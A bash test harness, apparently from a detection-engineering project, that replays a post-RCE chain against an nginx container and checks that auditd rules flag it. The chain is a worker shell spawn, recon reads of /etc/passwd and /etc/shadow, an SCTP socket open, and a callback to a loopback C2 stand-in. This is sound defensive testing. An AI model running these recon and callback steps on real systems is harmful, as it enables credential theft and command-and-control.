#!/bin/bash
# SBOB-EXAMPLES DEMO WATERMARK — scenario D harness: run the benign and
# post-RCE flows against the nginx fixture and capture the auditd windows.
# Demo reconstruction, loopback-only stand-ins (TDS §4). Grounding:
# NGINX2Root (CVE-2026-123007 et al., Xint 2026-11-18) + kernel SCTP LPE.
#
# Runs INSIDE the workload container (docker exec). The CI lane loads the
# SBoB-generated audit fragment (wazuh/audit/sbob/nginx-worker.rules) and,
# since M11 (issue #25), the harness-owned worker-uid attribution fragment
# (harness/attribution.rules) before invoking this script. The post-RCE
# worker activity is executed FOR REAL as the nginx worker uid (101) via
# setpriv — the RCE entry vector itself is not simulated (SBoB makes no
# claim about the exploit).
#
# Flow (same discipline as scenarios B/C):
#   warm-up      one benign request OUTSIDE any capture window
#   benign  win  / and /upstream — declared behavior only (silent)
#   drift   win  the post-RCE chain: worker shell spawn, recon reads, SCTP
#                socket (module autoload), C2 callback
#   capture      capture-window.sh filters the audit log into corpus-shaped
#                windows (node-scoped signature keys attributed to uid 0 =
#                host; the SCTP autoload runs modprobe as root; the
#                sctp-socket creation key is worker-attributed, M10)
#   pre-checks   fail loudly before any replay: side effects prove the
#                behaviors executed, and since M11 the live worker legs must
#                be KEYED node-side by the uid-101 attribution fragment
#                (exec / passwd+shadow opens / sctp socket / C2 connect);
#                benign must stay drift-free.
#   pid manifest each behavior process appends "bN <container-local pid>"
#                to $OUT/pids$SUFFIX.txt and holds a 0.4s tail so the
#                host-side NSpid poller (harness/nspid-poll.sh) samples it;
#                the lane pairs the manifest with the NSpid map so
#                check_capture.py attributes node-side records (GLOBAL pids)
#                back to the container and to the exact legs (M11)
set -euo pipefail

AUDIT_LOG="${AUDIT_LOG:-/var/log/audit/audit.log}"
OUT="${TELEMETRY_OUT:-/opt/telemetry}"
mkdir -p "$OUT"
SUFFIX="${WINDOW_SUFFIX:-}"   # M10 (issue #24): the already-loaded variant re-runs this
                             # harness with WINDOW_SUFFIX=-preloaded for second windows

# M11 (issue #25): container-local pid manifest. Each behavior appends
# "bN <pid>"; the lane copies this file out and pairs it with the NSpid map
# from harness/nspid-poll.sh so check_capture.py can attribute node-side
# records (GLOBAL pids) to the exact behavior legs. 0666 because the
# behavior processes run as worker uid 101 via setpriv.
PIDLOG="$OUT/pids$SUFFIX.txt"
: > "$PIDLOG"
chmod 666 "$PIDLOG"
export M11_PIDLOG="$PIDLOG"
echo "session $$" >> "$PIDLOG"

WORKER_UID=101   # the nginx worker user in the official image

req() { curl -s --max-time 20 "http://127.0.0.1:80$1" 2>/dev/null; }

rm -f /var/tmp/.pwned /tmp/c2-standin.log

echo "[harness] warm-up request (outside all windows)"
req / >/dev/null
req /upstream >/dev/null

echo "[harness] benign window"
B0=$(date +%s.%N)
BENIGN_RESP="$(req /; req /upstream)" || BENIGN_RESP="___http-request-failed"
B1=$(date +%s.%N)
printf '%s\n' "$BENIGN_RESP" | head -4

echo "[harness] drift window (post-RCE chain, executed as worker uid $WORKER_UID)"
echo "[harness] sctp module entries visible from the container: $(grep -c '^sctp ' /proc/modules 2>/dev/null || echo '?')"
D0=$(date +%s.%N)
# b1: worker shell spawn — what the RCE'd worker does first. The 0.4s tail
#     (M11) keeps the process observable to the host-side NSpid poller.
setpriv --reuid $WORKER_UID --regid $WORKER_UID --clear-groups \
  /bin/sh -c 'echo "b1 $$" >> "$M11_PIDLOG"; id > /var/tmp/.pwned; sleep 0.4' 2>/dev/null || echo "[harness] b1 spawn rc=$?"
# b2: recon reads outside the declared read paths (/etc/passwd, /etc/shadow).
#     Shell-builtin reads (M11) so the openat is done by the sh process
#     itself, matching the recorded corpus shape (comm="sh"); 0.4s tail for
#     the NSpid poller.
setpriv --reuid $WORKER_UID --regid $WORKER_UID --clear-groups \
  /bin/sh -c 'echo "b2 $$" >> "$M11_PIDLOG"; while IFS= read -r l; do :; done < /etc/passwd; IFS= read -r l < /etc/shadow; sleep 0.4' 2>/dev/null || echo "[harness] b2 recon rc=$?"
# b3: SCTP socket — on a fresh host the first SCTP open autoloads the sctp
#     kernel module (host-scope module-load signature, uid-0 modprobe); with
#     the M10 sctp-socket signature (SBoB (6,5)) the socket CREATION itself is
#     keyed node-side (sbob-sctp-socket, worker uid 101) — observable in BOTH
#     module states. The exploit work itself is inside the kernel and
#     invisible to userspace audit (recorded finding)
setpriv --reuid $WORKER_UID --regid $WORKER_UID --clear-groups \
  python3 -c 'import os,socket,time; open(os.environ["M11_PIDLOG"],"a").write("b3 %d\n" % os.getpid()); s=socket.socket(socket.AF_INET, socket.SOCK_STREAM, 132); print("[harness] b3 sctp socket fd:", s.fileno()); s.close(); time.sleep(0.4)' 2>&1 || echo "[harness] b3 sctp socket rc=$?"
# b5: C2 callback to the loopback stand-in (never the real C2)
setpriv --reuid $WORKER_UID --regid $WORKER_UID --clear-groups \
  python3 -c 'import os,socket,time; open(os.environ["M11_PIDLOG"],"a").write("b5 %d\n" % os.getpid()); s=socket.create_connection(("127.0.0.1",4446),3); s.sendall(b"GET / HTTP/1.0\r\nHost: c2-standin\r\n\r\n"); print("[harness] b5 c2 connected"); s.close(); time.sleep(0.4)' 2>&1 || echo "[harness] b5 c2 rc=$?"
D1=$(date +%s.%N)

sleep 10   # let auditd flush the window tail before reading the log back

echo "[harness] audit log view: $(wc -l < "$AUDIT_LOG") lines"
echo "[harness] drift window bounds: [$D0, $D1] (benign: [$B0, $B1])"
bash /opt/harness/capture-window.sh "$AUDIT_LOG" "$B0" "$B1" "$OUT/benign$SUFFIX.audit" "$D0" "$D1" "$OUT/drift$SUFFIX.audit"

echo "[harness] --- side effects (behaviors really executed) ---"
ls -la /var/tmp/.pwned 2>&1 || true
echo "[harness] C2 stand-in received: $(head -1 /tmp/c2-standin.log 2>/dev/null || echo '(nothing)')"
fail=0

test -s /var/tmp/.pwned \
  || { echo "FAIL: b1 worker shell spawn did not execute (no /var/tmp/.pwned)"; fail=1; }
grep -q 'GET / HTTP/1.0' /tmp/c2-standin.log 2>/dev/null \
  || { echo "FAIL: b5 C2 stand-in listener logged no callback"; fail=1; }
# M10 core observable: the SCTP socket CREATION must be keyed node-side in
# the drift window (worker uid 101) — this holds in BOTH sctp module states,
# closing the module-load signature's already-loaded silent window. The
# module-load record (uid 0) appears only on a fresh host.
grep -q 'key="sbob-sctp-socket"' "$OUT/drift$SUFFIX.audit" 2>/dev/null \
  || { echo "FAIL: no sbob-sctp-socket record in the drift window — the socket-creation signature did not observe b3"; fail=1; }
# M11 live worker legs: the uid-101 attribution fragment keys the actual
# worker syscalls node-side, so each leg must appear KEYED in the drift
# window (not just as a side effect). The exe-scoped generated fragment
# cannot tag a containerized worker (delta-7 analog); these close that.
grep -q 'key="sbob-exec-nginx-worker"' "$OUT/drift$SUFFIX.audit" 2>/dev/null \
  || { echo "FAIL: no sbob-exec-nginx-worker record in the drift window — b1 live exec not keyed (M11)"; fail=1; }
grep -q 'name="/etc/passwd"' "$OUT/drift$SUFFIX.audit" 2>/dev/null \
  || { echo "FAIL: no /etc/passwd PATH record in the drift window — b2 live recon not keyed (M11)"; fail=1; }
grep -q 'name="/etc/shadow"' "$OUT/drift$SUFFIX.audit" 2>/dev/null \
  || { echo "FAIL: no /etc/shadow PATH record in the drift window — b2 live recon not keyed (M11)"; fail=1; }
grep -q 'key="sbob-connect-nginx-worker"' "$OUT/drift$SUFFIX.audit" 2>/dev/null \
  || { echo "FAIL: no sbob-connect-nginx-worker record in the drift window — b5 live C2 callback not keyed (M11)"; fail=1; }

# safety assertion (TDS §4): every SOCKADDR in BOTH windows must be the
# declared upstream or loopback — no other destination, ever
for f in "$OUT/benign$SUFFIX.audit" "$OUT/drift$SUFFIX.audit"; do
  bad=$(grep -o 'saddr=[0-9A-F]*' "$f" | grep -v -E 'saddr=02001F900A606428|saddr=0200115E7F000001' || true)
  [ -n "$bad" ] && { echo "FAIL: non-stand-in socket address in $f: $bad"; fail=1; }
done

# benign purity
sig_drift_re='exe="/bin/sh"|/etc/passwd|/etc/shadow|/var/tmp/|saddr=0200115E7F000001'
if grep -Eq "$sig_drift_re" "$OUT/benign$SUFFIX.audit"; then
  echo "FAIL: benign window contains drift signatures:"; grep -E "$sig_drift_re" "$OUT/benign$SUFFIX.audit"; fail=1
fi
if [ -s "$OUT/benign$SUFFIX.audit" ]; then
  grep -q 'saddr=02001F900A606428' "$OUT/benign$SUFFIX.audit" \
    || { echo "FAIL: benign window has records but no declared upstream connect 10.96.100.40:8080"; fail=1; }
else
  echo "[harness] benign window empty (expected node-side shape — scenario-D delta-7 analog, drift-free by construction)"
fi

if [ "$fail" -ne 0 ]; then
  echo "[harness] benign window:"; cat "$OUT/benign$SUFFIX.audit"
  echo "[harness] drift window:"; cat "$OUT/drift$SUFFIX.audit"
  echo "FAIL: capture pre-checks failed"; exit 1
fi
echo "[harness] benign window:"; cat "$OUT/benign$SUFFIX.audit"
echo "[harness] drift window:"; cat "$OUT/drift$SUFFIX.audit"
echo "PASS: capture pre-checks (side effects present, live worker legs keyed: b1 exec, b2 recon, b3 sctp, b5 c2; benign drift-free, loopback-only)"
